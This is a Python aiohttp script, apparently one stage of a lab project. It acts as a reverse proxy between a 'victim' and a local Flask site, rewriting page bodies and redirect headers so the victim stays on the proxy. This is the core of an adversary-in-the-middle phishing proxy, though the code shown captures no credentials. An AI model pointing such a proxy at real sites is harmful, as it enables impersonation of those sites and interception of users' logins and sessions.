from aiohttp import web, ClientSession

# The real site we're proxying (Phase 1 Flask app)
TARGET_URL = "http://127.0.0.1:5000"
TARGET_HOST = "127.0.0.1:5000"

# Our proxy's own address (what the victim sees)
PROXY_HOST = "127.0.0.1:8080"

# Headers that must be removed/handled carefully since they don't
# make sense to forward as-is between hops
HOP_BY_HOP_HEADERS = {
    "content-length",
    "content-encoding",
    "transfer-encoding",
    "connection",
}


def rewrite_body(body: bytes, content_type: str) -> bytes:
    """
    Rewrites any occurrence of the real target's address
    into our proxy's address, so the victim never gets
    redirected away from the proxy.
    """
    text_types = ("text/", "application/json", "application/javascript")
    if not any(t in content_type for t in text_types):
        return body

    try:
        text = body.decode("utf-8")
    except UnicodeDecodeError:
        return body

    rewritten = text.replace(TARGET_HOST, PROXY_HOST)
    rewritten = rewritten.replace(TARGET_URL, f"http://{PROXY_HOST}")

    return rewritten.encode("utf-8")


async def handle_request(request: web.Request) -> web.Response:
    """
    Receives a request from the victim's browser,
    forwards it to the real target site,
    rewrites the response body if needed,
    and returns it back to the victim.
    """
    target_url = f"{TARGET_URL}{request.path_qs}"

    method = request.method
    headers = dict(request.headers)
    body = await request.read()

    headers["Host"] = TARGET_HOST

    async with ClientSession() as session:
        async with session.request(
            method,
            target_url,
            headers=headers,
            data=body,
            allow_redirects=False,
        ) as target_response:
            response_body = await target_response.read()

            content_type = target_response.headers.get("Content-Type", "")
            response_body = rewrite_body(response_body, content_type)

            response_headers = {
                k: v
                for k, v in target_response.headers.items()
                if k.lower() not in HOP_BY_HOP_HEADERS
            }

            if "Location" in response_headers:
                response_headers["Location"] = response_headers["Location"].replace(
                    TARGET_HOST, PROXY_HOST
                )

            proxy_response = web.Response(
                body=response_body,
                status=target_response.status,
                headers=response_headers,
            )
            return proxy_response


app = web.Application()
app.router.add_route("*", "/{tail:.*}", handle_request)

if __name__ == "__main__":
    print("Reverse proxy running at http://127.0.0.1:8080")
    print(f"Forwarding to target: {TARGET_URL}")
    web.run_app(app, host="127.0.0.1", port=8080)